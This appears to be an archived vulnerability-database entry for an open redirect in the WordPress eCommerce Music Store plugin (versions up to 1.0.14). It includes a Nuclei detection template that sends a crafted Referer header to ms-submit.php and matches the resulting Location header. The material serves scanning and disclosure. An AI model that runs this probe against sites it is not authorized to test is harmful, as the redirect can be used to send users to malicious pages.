---
title: 'music-store-open-redirect: WordPress eCommerce Music Store <=1.0.14 - Open Redirect'
cve: ''
severity: 中危
type: ''
vendor: wordpress
product: WordPress eCommerce Music Store
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/music-store-open-redirect.yaml
biupoc_url: https://poc.biu.life/ti/WcUoJ4_11UI_W505-XfgiXvkZvXtqNKUrdedj3PR9aKRNGDOa0S3_pEVjPDkLjkGoT-uSk59kd4HDT_aV97Kk7DuWgbD0avYthgTsEXAqmlOyS1UyYKskqmLzZDaplT01w
references:
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-music-store-open-redirect-1-0-14/
- https://wpscan.com/vulnerability/d73f6575-eb86-480c-bde1-f8765870cdd1/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/music-store/music-store-wordpress-ecommerce-1015-open-redirect
- https://s4e.io/tools/wordpress-ecommerce-music-store-open-redirect
- https://seclists.org/fulldisclosure/2015/Jul/113
- https://seguridadwp.es/vulnerabilidades-wp/2015/07/music-store-music-store-wordpress-ecommerce-1-0-15-open-redirect-e93f5bb9
---

# music-store-open-redirect: WordPress eCommerce Music Store <=1.0.14 - Open Redirect

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WcUoJ4_11UI_W505-XfgiXvkZvXtqNKUrdedj3PR9aKRNGDOa0S3_pEVjPDkLjkGoT-uSk59kd4HDT_aV97Kk7DuWgbD0avYthgTsEXAqmlOyS1UyYKskqmLzZDaplT01w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress eCommerce Music Store
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress eCommerce Music Store plugin through 1.0.14 contains an open redirect vulnerability via the referer header. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: music-store-open-redirect

info:
  name: WordPress eCommerce Music Store <=1.0.14 - Open Redirect
  author: dhiyaneshDk
  severity: medium
  description: WordPress eCommerce Music Store plugin through 1.0.14 contains an open redirect vulnerability via the referer header. An attacker can redirect a user to a malicious site and possibly obtain sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://wpscan.com/vulnerability/d73f6575-eb86-480c-bde1-f8765870cdd1
    - https://seclists.org/fulldisclosure/2015/Jul/113
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 6.1
    cwe-id: CWE-601
  metadata:
    max-request: 1
  tags: musicstore,wp,wpscan,seclists,wordpress,redirect,wp-plugin,vuln

http:
  - raw:
      - |
        GET /wp-content/plugins/music-store/ms-core/ms-submit.php HTTP/1.1
        Host: {{Hostname}}
        Referer: https://interact.sh

    matchers:
      - type: regex
        part: header
        regex:
          - '(?m)^(?:Location\s*?:\s*?)(?:https?:\/\/|\/\/|\/\\\\|\/\\)(?:[a-zA-Z0-9\-_\.@]*)interact\.sh\/?(\/|[^.].*)?$' # https://regex101.com/r/L403F0/1
# digest: 4b0a00483046022100db20efbad6b160f48acd77df26c4c002174f2fe7dcd5aa252fa8feb53ced55ed022100f317baa1945ec20278751d57b53ca4a8807351487ab0a3e4548d7d22021540be:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_music-store-open-redirect-wordpress-ecommerce-music-store-1-0-14-open-redirect.yaml`](../../pocs/2025/2025_music-store-open-redirect-wordpress-ecommerce-music-store-1-0-14-open-redirect.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/music-store-open-redirect.yaml
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-music-store-open-redirect-1-0-14/
- https://wpscan.com/vulnerability/d73f6575-eb86-480c-bde1-f8765870cdd1/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/music-store/music-store-wordpress-ecommerce-1015-open-redirect
- https://s4e.io/tools/wordpress-ecommerce-music-store-open-redirect
- https://seclists.org/fulldisclosure/2015/Jul/113
- https://seguridadwp.es/vulnerabilidades-wp/2015/07/music-store-music-store-wordpress-ecommerce-1-0-15-open-redirect-e93f5bb9
